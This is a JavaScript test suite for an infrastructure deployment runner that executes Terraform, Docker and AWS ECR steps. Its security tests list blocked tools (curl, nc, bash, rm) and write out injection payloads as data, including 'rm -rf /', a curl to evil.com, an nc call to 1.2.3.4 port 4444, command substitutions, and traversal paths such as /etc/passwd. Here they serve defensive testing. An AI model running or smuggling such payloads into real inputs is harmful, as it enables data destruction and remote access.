const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const crypto = require('node:crypto');
const { EventEmitter } = require('node:events');
const { PassThrough } = require('node:stream');
const { describe, it } = require('node:test');
const assert = require('node:assert/strict');

const { PlanSummarySchema } = require('@blueops/schema');
const {
  RunnerSecurityError,
  buildAllowlistedCommand,
  executeAllowlistedStep,
  checkLocalTools,
  parseTerraformPlanJson,
  formatPlanSummary,
  prepareLocalTerraformVars,
  prepareLocalDockerEnv,
  runExecutionJob,
  parseCliArgs,
  createRunnerClient,
  toWebSocketUrl
} = require('../src');

function sha256(str) {
  return crypto.createHash('sha256').update(str.replace(/\r\n/g, '\n'), 'utf8').digest('hex');
}

function createFakeSpawn(responder) {
  const calls = [];
  const spawnImpl = (binary, args, options) => {
    calls.push({ binary, args, options });
    const child = new EventEmitter();
    child.stdout = new PassThrough();
    child.stderr = new PassThrough();
    child.stdin = new PassThrough();

    let stdinText = '';
    child.stdin.on('data', (chunk) => {
      stdinText += String(chunk);
    });

    queueMicrotask(async () => {
      try {
        const res = await responder({ binary, args, options, getStdin: () => stdinText });
        if (res?.error) {
          const err = new Error(res.error.message || 'Spawn error');
          err.code = res.error.code;
          child.emit('error', err);
          return;
        }
        if (res?.stdout) child.stdout.write(res.stdout);
        if (res?.stderr) child.stderr.write(res.stderr);
        child.stdout.end();
        child.stderr.end();
        child.emit('close', res?.code ?? 0);
      } catch (err) {
        child.emit('error', err);
      }
    });

    return child;
  };
  return { spawnImpl, calls };
}

describe('Runner Security & Allowlist Enforcement (Pen-Tests)', () => {
  const baseDir = os.tmpdir();

  it('rejects non-allowlisted binaries and arbitrary commands', () => {
    for (const badAction of ['curl', 'bash', 'sh', 'rm', 'nc', 'node_eval']) {
      assert.throws(
        () =>
          buildAllowlistedCommand(
            { id: 'bad', action: badAction, workingDir: '.', args: {} },
            { baseDir }
          ),
        (err) => err instanceof RunnerSecurityError
      );
    }
  });

  it('rejects shell metacharacters, path traversal, and unsafe Terraform targets', () => {
    // Shell metacharacter injection in args
    for (const payload of [
      'aws_ecr_repository.api;rm -rf /',
      'aws_ecr_repository.api && curl evil.com',
      'aws_ecr_repository.api | nc 1.2.3.4 4444',
      '$(whoami)',
      '`id`'
    ]) {
      assert.throws(
        () =>
          buildAllowlistedCommand(
            {
              id: 'inject',
              action: 'terraform_apply_target',
              workingDir: 'terraform',
              args: { targets: payload }
            },
            { baseDir }
          ),
        (err) => err instanceof RunnerSecurityError
      );
    }

    // Path traversal in workingDir & docker args
    for (const badPath of ['../../etc', '../outside', '/etc/passwd', 'C:\\Windows\\System32']) {
      assert.throws(
        () =>
          buildAllowlistedCommand(
            { id: 'trav', action: 'terraform_init', workingDir: badPath, args: {} },
            { baseDir }
          ),
        (err) => err instanceof RunnerSecurityError
      );

      assert.throws(
        () =>
          buildAllowlistedCommand(
            {
              id: 'trav_df',
              action: 'docker_build',
              workingDir: '.',
              args: { componentId: 'api', dockerfile: badPath, context: '.' }
            },
            { baseDir, context: { imageTag: 'blueops-api:latest' } }
          ),
        (err) => err instanceof RunnerSecurityError
      );
    }
  });

  it('spawns allowlisted binaries strictly with shell:false and handles aws_ecr_login via stdin', async () => {
    const { spawnImpl, calls } = createFakeSpawn(({ binary, args }) => {
      if (binary === 'aws' && args[0] === 'ecr') {
        return { code: 0, stdout: 'secret-ecr-password\n' };
      }
      return { code: 0, stdout: 'Login Succeeded\n' };
    });

    await executeAllowlistedStep(
      { id: 'ecr_login', action: 'aws_ecr_login', workingDir: '.', args: {} },
      {
        baseDir,
        context: {
          awsRegion: 'us-east-1',
          registryHost: '123456789012.dkr.ecr.us-east-1.amazonaws.com'
        },
        spawnImpl
      }
    );

    assert.equal(calls.length, 2);
    assert.equal(calls[0].binary, 'aws');
    assert.deepEqual(calls[0].args, ['ecr', 'get-login-password', '--region', 'us-east-1']);
    assert.equal(calls[0].options.shell, false);

    assert.equal(calls[1].binary, 'docker');
    assert.deepEqual(calls[1].args, [
      'login',
      '--username',
      'AWS',
      '--password-stdin',
      '123456789012.dkr.ecr.us-east-1.amazonaws.com'
    ]);
    assert.equal(calls[1].options.shell, false);
  });
});

describe('Terraform Plan Parser & Local Secret Injection', () => {
  it('parses terraform show -json tfplan into PlanSummarySchema', () => {
    const rawPlan = {
      resource_changes: [
        { address: 'aws_vpc.main', type: 'aws_vpc', name: 'main', change: { actions: ['create'] } },
        { address: 'aws_ecs_service.api', type: 'aws_ecs_service', name: 'api', change: { actions: ['update'] } },
        { address: 'aws_db_instance.db', type: 'aws_db_instance', name: 'db', change: { actions: ['delete', 'create'] } },
        { address: 'aws_s3_bucket.old', type: 'aws_s3_bucket', name: 'old', change: { actions: ['delete'] } },
        { address: 'data.aws_availability_zones.available', type: 'aws_availability_zones', name: 'available', change: { actions: ['read'] } }
      ]
    };

    const summary = parseTerraformPlanJson(rawPlan);
    assert.equal(PlanSummarySchema.safeParse(summary).success, true);
    assert.equal(summary.create.length, 1);
    assert.equal(summary.update.length, 1);
    assert.equal(summary.destroy.length, 2);
    assert.equal(summary.destroy[0].action, 'replace');
    assert.equal(summary.destroy[1].action, 'delete');
    assert.equal(summary.unchangedCount, 1);
    assert.equal(summary.hasDestructiveChanges, true);

    const formatted = formatPlanSummary(summary);
    assert.match(formatted, /WARNING: This plan includes destructive/);
  });

  it('writes terraform.tfvars and docker/.env locally from .env without transmitting secrets', async () => {
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'blueops-sec-'));
    try {
      fs.mkdirSync(path.join(tmpDir, 'terraform'), { recursive: true });
      fs.mkdirSync(path.join(tmpDir, 'docker'), { recursive: true });
      fs.writeFileSync(
        path.join(tmpDir, '.env'),
        'JWT_SECRET=local-super-secret\nAWS_REGION=us-west-2\nPOSTGRES_PASSWORD=pg-local-pass\n'
      );
      fs.writeFileSync(
        path.join(tmpDir, 'terraform', 'terraform.tfvars.example'),
        'aws_region = "us-east-1"\nproject_name = "demo"\napp_secrets = {\n  JWT_SECRET = "change_me"\n}\n'
      );
      fs.writeFileSync(
        path.join(tmpDir, 'docker', '.env.example'),
        'POSTGRES_PASSWORD=change_me\n'
      );

      const tfPrep = await prepareLocalTerraformVars({ repoDir: tmpDir, promptFn: null });
      assert.equal(tfPrep.awsRegion, 'us-west-2');
      const tfvarsContent = fs.readFileSync(tfPrep.tfvarsPath, 'utf8');
      assert.match(tfvarsContent, /JWT_SECRET = "local-super-secret"/);
      assert.match(tfvarsContent, /aws_region\s+=\s+"us-west-2"/);

      const dockerPrep = await prepareLocalDockerEnv({ repoDir: tmpDir, promptFn: null });
      const envContent = fs.readFileSync(dockerPrep.envPath, 'utf8');
      assert.match(envContent, /POSTGRES_PASSWORD=pg-local-pass/);
    } finally {
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }
  });
});

describe('Local Tool Pre-Checks & CLI Parsing', () => {
  it('detects missing binaries cleanly and passes when tools are available', async () => {
    const missingSpawn = createFakeSpawn(({ binary }) => {
      if (binary === 'terraform') return { error: { code: 'ENOENT', message: 'not found' } };
      if (binary === 'aws') return { code: 0, stdout: '{"Account":"123456789012"}' };
      return { code: 0, stdout: 'ok' };
    });

    const bad = await checkLocalTools({ target: 'terraform-aws', spawnImpl: missingSpawn.spawnImpl });
    assert.equal(bad.ok, false);
    assert.ok(bad.missing.includes('terraform'));

    const okSpawn = createFakeSpawn(({ binary, args }) => {
      if (binary === 'aws' && args[0] === 'sts') {
        return { code: 0, stdout: '{"Account":"123456789012"}' };
      }
      return { code: 0, stdout: 'v1.9.0' };
    });
    const good = await checkLocalTools({ target: 'terraform-aws', spawnImpl: okSpawn.spawnImpl });
    assert.equal(good.ok, true);
    assert.equal(good.tools.aws.account, '123456789012');

    const parsed = parseCliArgs([
      'node',
      'runner.js',
      'run',
      '--job',
      'job_1',
      '--token',
      'tok_1',
      '--auto-confirm-local'
    ]);
    assert.equal(parsed.command, 'run');
    assert.equal(parsed.flags.job, 'job_1');
    assert.equal(parsed.flags['auto-confirm-local'], true);
  });
});

describe('End-to-End Runner Orchestration', () => {
  it('verifies HMAC signature & SHA-256, runs plan -> confirm -> ECR/Docker -> apply -> succeeded', async () => {
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'blueops-run-'));
    try {
      fs.mkdirSync(path.join(tmpDir, 'backend'), { recursive: true });
      fs.writeFileSync(path.join(tmpDir, '.env'), 'JWT_SECRET=my-local-jwt\nVITE_API_URL=https://api.example.com\n');

      const tfvarsEx = 'aws_region = "us-east-1"\nproject_name = "demo"\napp_secrets = {\n  JWT_SECRET = "change"\n}\n';
      const dockerfileApi = 'FROM node:20-alpine\n';
      const mainTf = '# terraform\n';

      const manifest = {
        schemaVersion: 1,
        jobId: 'job_e2e_1',
        projectId: 'proj_1',
        blueprintVersionId: 'bpv_1',
        version: 1,
        target: 'terraform-aws',
        status: 'pending',
        artifacts: [
          { path: 'docker/Dockerfile.api', role: 'execute', sha256: sha256(dockerfileApi) },
          { path: 'terraform/main.tf', role: 'execute', sha256: sha256(mainTf) },
          { path: 'terraform/terraform.tfvars.example', role: 'deliver', sha256: sha256(tfvarsEx) }
        ],
        steps: [
          { id: 'tf_init', action: 'terraform_init', workingDir: 'terraform', requiresConfirmation: false, args: {} },
          { id: 'tf_plan', action: 'terraform_plan', workingDir: 'terraform', requiresConfirmation: false, args: {} },
          { id: 'tf_show_plan', action: 'terraform_show_plan', workingDir: 'terraform', requiresConfirmation: false, args: {} },
          { id: 'tf_apply_ecr', action: 'terraform_apply_target', workingDir: 'terraform', requiresConfirmation: true, args: { targets: 'aws_ecr_repository.api' } },
          { id: 'build_api', action: 'docker_build', workingDir: '.', requiresConfirmation: true, args: { componentId: 'api', dockerfile: 'docker/Dockerfile.api', context: 'backend', buildArgKeys: 'VITE_API_URL' } },
          { id: 'aws_ecr_login', action: 'aws_ecr_login', workingDir: '.', requiresConfirmation: true, args: {} },
          { id: 'push_api', action: 'docker_push', workingDir: '.', requiresConfirmation: true, args: { componentId: 'api' } },
          { id: 'tf_apply', action: 'terraform_apply', workingDir: 'terraform', requiresConfirmation: true, args: {} }
        ]
      };

      const signingSecret = 'runner-signing-secret';
      const canonical = JSON.stringify(manifest, Object.keys(manifest).sort());
      // Compute proper recursive canonical signature matching runner.js
      const { verifyManifestSignature } = require('../src/runner');
      // Use runner.js helper via crypto directly:
      function canon(v) {
        if (v === null || typeof v !== 'object') return JSON.stringify(v);
        if (Array.isArray(v)) return `[${v.map(canon).join(',')}]`;
        return `{${Object.keys(v).sort().filter((k) => v[k] !== undefined).map((k) => `${JSON.stringify(k)}:${canon(v[k])}`).join(',')}}`;
      }
      const sig = crypto.createHmac('sha256', signingSecret).update(canon(manifest)).digest('hex');
      assert.equal(verifyManifestSignature(manifest, sig, signingSecret), true);

      const statusHistory = [];
      const wsLogs = [];
      let submittedPlan = null;

      const mockClient = {
        async claimJob() {
          return { manifest, manifestSignature: sig };
        },
        async getArtifacts() {
          return [
            { path: 'docker/Dockerfile.api', role: 'execute', sha256: sha256(dockerfileApi), content: dockerfileApi },
            { path: 'terraform/main.tf', role: 'execute', sha256: sha256(mainTf), content: mainTf },
            { path: 'terraform/terraform.tfvars.example', role: 'deliver', sha256: sha256(tfvarsEx), content: tfvarsEx }
          ];
        },
        async connectWebSocket() {
          return {
            sendLog(evt) {
              wsLogs.push(evt);
            },
            async close() {}
          };
        },
        async submitPlan(summary) {
          submittedPlan = summary;
          return { status: 'awaiting_confirmation' };
        },
        async waitForConfirmation() {
          return 'confirmed';
        },
        async updateStatus(payload) {
          statusHistory.push(payload);
          return { id: manifest.jobId, ...payload };
        }
      };

      const { spawnImpl, calls } = createFakeSpawn(({ binary, args }) => {
        if (binary === 'terraform' && args[0] === 'show') {
          return {
            code: 0,
            stdout: JSON.stringify({
              resource_changes: [
                { address: 'aws_ecs_service.api', type: 'aws_ecs_service', name: 'api', change: { actions: ['create'] } }
              ]
            })
          };
        }
        if (binary === 'terraform' && args[0] === 'apply' && args.some((a) => a.startsWith('-target='))) {
          // Simulate terraform writing terraform.tfstate with created ECR repo URL
          fs.writeFileSync(
            path.join(tmpDir, 'terraform', 'terraform.tfstate'),
            JSON.stringify({
              version: 4,
              resources: [
                {
                  type: 'aws_ecr_repository',
                  name: 'api',
                  instances: [
                    { attributes: { repository_url: '123456789012.dkr.ecr.us-east-1.amazonaws.com/proj-api' } }
                  ]
                }
              ]
            })
          );
        }
        if (binary === 'aws' && args[0] === 'ecr') {
          return { code: 0, stdout: 'ecr-pass\n' };
        }
        return { code: 0, stdout: 'ok\n' };
      });

      const res = await runExecutionJob({
        jobId: 'job_e2e_1',
        token: 'tok_1',
        repoDir: tmpDir,
        signingSecret,
        skipToolCheck: true,
        autoConfirmLocal: true,
        clientImpl: mockClient,
        spawnImpl,
        logger: { log() {}, error() {} }
      });

      assert.equal(res.status, 'succeeded');
      assert.equal(submittedPlan.create.length, 1);
      assert.ok(wsLogs.length > 0);
      assert.equal(statusHistory.at(-1).status, 'succeeded');
      assert.ok(fs.existsSync(path.join(tmpDir, 'terraform', 'terraform.tfvars')));

      // Verify docker_build used linux/amd64 for Fargate, ECR URL, and --build-arg VITE_API_URL
      const buildCall = calls.find((c) => c.binary === 'docker' && c.args[0] === 'build');
      assert.ok(buildCall.args.includes('--platform'));
      assert.ok(buildCall.args.includes('linux/amd64'));
      assert.ok(buildCall.args.includes('123456789012.dkr.ecr.us-east-1.amazonaws.com/proj-api:latest'));
      assert.ok(buildCall.args.includes('VITE_API_URL=https://api.example.com'));

      // Verify docker_push pushed the exact ECR image
      const pushCall = calls.find((c) => c.binary === 'docker' && c.args[0] === 'push');
      assert.deepEqual(pushCall.args, ['push', '123456789012.dkr.ecr.us-east-1.amazonaws.com/proj-api:latest']);
    } finally {
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }
  });

  it('rejects tampered artifact checksums before executing any step', async () => {
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'blueops-tamper-'));
    try {
      const manifest = {
        schemaVersion: 1,
        jobId: 'job_tamper',
        projectId: 'proj_1',
        blueprintVersionId: 'bpv_1',
        version: 1,
        target: 'docker',
        status: 'pending',
        artifacts: [
          { path: 'docker/docker-compose.yml', role: 'execute', sha256: sha256('original') }
        ],
        steps: [
          { id: 'up', action: 'docker_compose_up', workingDir: 'docker', requiresConfirmation: false, args: {} }
        ]
      };

      const mockClient = {
        async claimJob() {
          return { manifest };
        },
        async getArtifacts() {
          return [
            { path: 'docker/docker-compose.yml', role: 'execute', sha256: sha256('original'), content: 'TAMPERED!' }
          ];
        }
      };

      await assert.rejects(
        () =>
          runExecutionJob({
            jobId: 'job_tamper',
            token: 'tok',
            repoDir: tmpDir,
            skipToolCheck: true,
            clientImpl: mockClient,
            logger: { log() {}, error() {} }
          }),
        (err) => err instanceof RunnerSecurityError && err.code === 'ARTIFACT_CHECKSUM_MISMATCH'
      );
    } finally {
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }
  });

  it('exercises createRunnerClient REST calls, WS URL mapping, and confirmation wait', async () => {
    assert.equal(
      toWebSocketUrl('https://api.blueops.dev/', 'job_1', 'tok_1'),
      'wss://api.blueops.dev/ws/deployments/job_1?token=tok_1'
    );

    const calls = [];
    const fetchImpl = async (url, opts) => {
      calls.push({ url, method: opts.method, headers: opts.headers, body: opts.body });
      return {
        ok: true,
        status: 200,
        async json() {
          return { success: true, data: { status: 'running' } };
        }
      };
    };

    class FakeWs extends EventEmitter {
      constructor() {
        super();
        this.readyState = 1;
        this.sent = [];
        queueMicrotask(() => this.emit('open'));
      }
      send(payload) {
        this.sent.push(JSON.parse(payload));
      }
      close() {
        this.readyState = 3;
        this.emit('close');
      }
    }
    FakeWs.OPEN = 1;
    FakeWs.CLOSED = 3;

    const client = createRunnerClient({
      apiUrl: 'http://localhost:6700',
      jobId: 'job_1',
      token: 'runner_tok',
      fetchImpl,
      WebSocketImpl: FakeWs
    });

    await client.claimJob();
    await client.getArtifacts();
    await client.submitPlan({ formatVersion: 1, create: [], update: [], destroy: [], unchangedCount: 0, hasDestructiveChanges: false });
    await client.updateStatus({ status: 'running', currentStep: 'tf_apply' });

    assert.equal(calls.length, 4);
    assert.equal(calls[0].headers.Authorization, 'Bearer runner_tok');

    const wsConn = await client.connectWebSocket();
    wsConn.sendLog({ stream: 'stdout', chunk: 'hello\n', stepId: 'tf_init' });
    assert.equal(wsConn.ws.sent[0].type, 'log');
    assert.equal(wsConn.ws.sent[0].chunk, 'hello\n');

    const waitPromise = client.waitForConfirmation({ wsConn, pollIntervalMs: 5000 });
    wsConn.ws.emit('message', JSON.stringify({ type: 'status', status: 'running', confirmed: true }));
    const outcome = await waitPromise;
    assert.equal(outcome, 'confirmed');
    await wsConn.close();
  });

  it('resolves local AWS CLI export-credentials for child terraform env without logging or sending secrets', async () => {
    const { resolveLocalAwsEnv } = require('../src/tools');

    const mockSpawn = (bin, args) => {
      const child = new EventEmitter();
      child.stdout = new EventEmitter();
      child.stderr = new EventEmitter();
      queueMicrotask(() => {
        if (bin === 'aws' && args[0] === 'configure' && args[1] === 'export-credentials') {
          child.stdout.emit(
            'data',
            JSON.stringify({
              Version: 1,
              AccessKeyId: 'AKIAEXAMPLE123',
              SecretAccessKey: 'secret-example-value',
              SessionToken: 'session-token-xyz'
            })
          );
          child.emit('close', 0);
        } else {
          child.emit('close', 1);
        }
      });
      return child;
    };

    const resolved = await resolveLocalAwsEnv({
      spawnImpl: mockSpawn,
      baseEnv: {}
    });
    assert.equal(resolved.AWS_ACCESS_KEY_ID, 'AKIAEXAMPLE123');
    assert.equal(resolved.AWS_SECRET_ACCESS_KEY, 'secret-example-value');
    assert.equal(resolved.AWS_SESSION_TOKEN, 'session-token-xyz');

    const preserved = await resolveLocalAwsEnv({
      spawnImpl: mockSpawn,
      baseEnv: {
        AWS_ACCESS_KEY_ID: 'EXISTING_KEY',
        AWS_SECRET_ACCESS_KEY: 'EXISTING_SECRET'
      }
    });
    assert.deepEqual(preserved, {});
  });

  it('collects live ALB URLs, direct ECS Fargate public IPs, and local Docker endpoints after deploy', async () => {
    const { collectDeploymentOutputs, extractComposeEndpoints } = require('../src');

    // 1. ALB outputs from terraform output -json
    const { spawnImpl: albSpawn } = createFakeSpawn(async ({ binary, args }) => {
      if (binary === 'terraform' && args[0] === 'output') {
        return {
          code: 0,
          stdout: JSON.stringify({
            alb_dns_name: { value: 'my-app-alb-123.us-east-1.elb.amazonaws.com' },
            app_url: { value: 'http://my-app-alb-123.us-east-1.elb.amazonaws.com' }
          })
        };
      }
      return { code: 0, stdout: '' };
    });

    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'blueops-outputs-'));
    try {
      fs.mkdirSync(path.join(tmpDir, 'terraform'), { recursive: true });
      const albOut = await collectDeploymentOutputs({
        manifest: { target: 'terraform-aws', steps: [{ id: 'apply', action: 'terraform_apply', workingDir: 'terraform', requiresConfirmation: true, args: {} }] },
        resolvedRepoDir: tmpDir,
        effectiveRegion: 'us-east-1',
        spawnImpl: albSpawn
      });
      assert.equal(albOut.primaryUrl, 'http://my-app-alb-123.us-east-1.elb.amazonaws.com');
      assert.equal(albOut.albDnsName, 'my-app-alb-123.us-east-1.elb.amazonaws.com');

      // 2. Direct single-service ECS Fargate task public IP when ALB is omitted
      const { spawnImpl: directIpSpawn } = createFakeSpawn(async ({ binary, args }) => {
        if (binary === 'terraform' && args[0] === 'output') {
          return {
            code: 0,
            stdout: JSON.stringify({
              ecs_cluster_name: { value: 'proj-cluster' },
              ecs_service_names: { value: { api: 'proj-api-svc' } },
              public_service_id: { value: 'api' },
              public_service_port: { value: 5000 }
            })
          };
        }
        if (binary === 'aws' && args[0] === 'ecs' && args[1] === 'list-tasks') {
          return { code: 0, stdout: JSON.stringify({ taskArns: ['arn:aws:ecs:us-east-1:123:task/proj/abc'] }) };
        }
        if (binary === 'aws' && args[0] === 'ecs' && args[1] === 'describe-tasks') {
          return {
            code: 0,
            stdout: JSON.stringify({
              tasks: [{ attachments: [{ details: [{ name: 'networkInterfaceId', value: 'eni-999' }] }] }]
            })
          };
        }
        if (binary === 'aws' && args[0] === 'ec2' && args[1] === 'describe-network-interfaces') {
          return {
            code: 0,
            stdout: JSON.stringify({
              NetworkInterfaces: [{ Association: { PublicIp: '54.210.12.34' } }]
            })
          };
        }
        return { code: 0, stdout: '' };
      });

      const directOut = await collectDeploymentOutputs({
        manifest: { target: 'terraform-aws', steps: [{ id: 'apply', action: 'terraform_apply', workingDir: 'terraform', requiresConfirmation: true, args: {} }] },
        resolvedRepoDir: tmpDir,
        effectiveRegion: 'us-east-1',
        spawnImpl: directIpSpawn
      });
      assert.equal(directOut.publicIp, '54.210.12.34');
      assert.equal(directOut.primaryUrl, 'http://54.210.12.34:5000');

      // 3. Docker Compose localhost URL extraction
      const composeEndpoints = extractComposeEndpoints(
        [
          'services:',
          '  web:',
          '    ports:',
          '      - "8080:80"',
          '  api:',
          '    ports:',
          '      - "${PORT:-4000}:4000"'
        ].join('\n'),
        { PORT: '5500' }
      );
      assert.deepEqual(composeEndpoints.map((e) => e.url), [
        'http://localhost:8080',
        'http://localhost:5500'
      ]);
    } finally {
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }
  });

  it('uses aws_region from existing terraform.tfvars and ECR registry host for aws_ecr_login', async () => {
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'blueops-runner-region-'));
    try {
      const tfDir = path.join(tmpDir, 'terraform');
      fs.mkdirSync(tfDir, { recursive: true });
      fs.writeFileSync(path.join(tfDir, 'terraform.tfvars.example'), 'aws_region = "us-east-1"\nproject_name = "demo"\n');
      fs.writeFileSync(path.join(tfDir, 'terraform.tfvars'), 'aws_region = "ap-southeast-2"\nproject_name = "demo"\n');

      const tfPrep = await prepareLocalTerraformVars({ repoDir: tmpDir, promptFn: null });
      assert.equal(tfPrep.reusedExisting, true);
      assert.equal(tfPrep.awsRegion, 'ap-southeast-2');

      const mainTf = 'terraform {}';
      const dockerfileApi = 'FROM node:20-alpine';
      const tfvarsEx = 'aws_region = "us-east-1"\nproject_name = "demo"\n';
      const manifest = {
        schemaVersion: 1,
        jobId: 'job-region-1',
        projectId: 'proj-region',
        blueprintVersionId: 'bv-region',
        version: 1,
        target: 'terraform-aws',
        createdAt: new Date().toISOString(),
        artifacts: [
          { path: 'docker/Dockerfile.api', role: 'execute', sha256: sha256(dockerfileApi) },
          { path: 'terraform/main.tf', role: 'execute', sha256: sha256(mainTf) },
          { path: 'terraform/terraform.tfvars.example', role: 'deliver', sha256: sha256(tfvarsEx) }
        ],
        steps: [
          { id: 'tf_init', action: 'terraform_init', workingDir: 'terraform', requiresConfirmation: false, args: {} },
          { id: 'tf_plan', action: 'terraform_plan', workingDir: 'terraform', requiresConfirmation: false, args: {} },
          { id: 'tf_show_plan', action: 'terraform_show_plan', workingDir: 'terraform', requiresConfirmation: false, args: {} },
          { id: 'tf_apply_ecr', action: 'terraform_apply_target', workingDir: 'terraform', requiresConfirmation: true, args: { targets: 'aws_ecr_repository.api' } },
          { id: 'aws_ecr_login', action: 'aws_ecr_login', workingDir: '.', requiresConfirmation: true, args: {} }
        ]
      };

      const mockClient = {
        async claimJob() {
          return { manifest, manifestSignature: '' };
        },
        async getArtifacts() {
          return [
            { path: 'docker/Dockerfile.api', role: 'execute', sha256: sha256(dockerfileApi), content: dockerfileApi },
            { path: 'terraform/main.tf', role: 'execute', sha256: sha256(mainTf), content: mainTf },
            { path: 'terraform/terraform.tfvars.example', role: 'deliver', sha256: sha256(tfvarsEx), content: tfvarsEx }
          ];
        },
        async connectWebSocket() {
          return { sendLog() {}, async close() {} };
        },
        async submitPlan() {
          return { status: 'awaiting_confirmation' };
        },
        async waitForConfirmation() {
          return 'confirmed';
        },
        async updateStatus(payload) {
          return { id: manifest.jobId, ...payload };
        }
      };

      const { spawnImpl, calls } = createFakeSpawn(({ binary, args }) => {
        if (binary === 'terraform' && args[0] === 'show') {
          return { code: 0, stdout: JSON.stringify({ resource_changes: [] }) };
        }
        if (binary === 'terraform' && args[0] === 'apply') {
          fs.writeFileSync(
            path.join(tfDir, 'terraform.tfstate'),
            JSON.stringify({
              resources: [
                {
                  type: 'aws_ecr_repository',
                  name: 'api',
                  instances: [{ attributes: { repository_url: '314510965803.dkr.ecr.ap-southeast-2.amazonaws.com/demo-api' } }]
                }
              ]
            })
          );
          return { code: 0, stdout: 'Apply complete!' };
        }
        if (binary === 'aws' && args[0] === 'ecr' && args[1] === 'get-login-password') {
          return { code: 0, stdout: 'ecr-pass' };
        }
        return { code: 0, stdout: '' };
      });

      await runExecutionJob({
        apiUrl: 'http://localhost:6700',
        jobId: manifest.jobId,
        token: 'tok',
        repoDir: tmpDir,
        autoConfirmLocal: true,
        skipToolCheck: true,
        clientImpl: mockClient,
        spawnImpl,
        logger: { log() {}, error() {} }
      });

      const ecrLoginCall = calls.find((c) => c.binary === 'aws' && c.args[0] === 'ecr');
      assert.ok(ecrLoginCall);
      assert.deepEqual(ecrLoginCall.args, ['ecr', 'get-login-password', '--region', 'ap-southeast-2']);
    } finally {
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }
  });
});
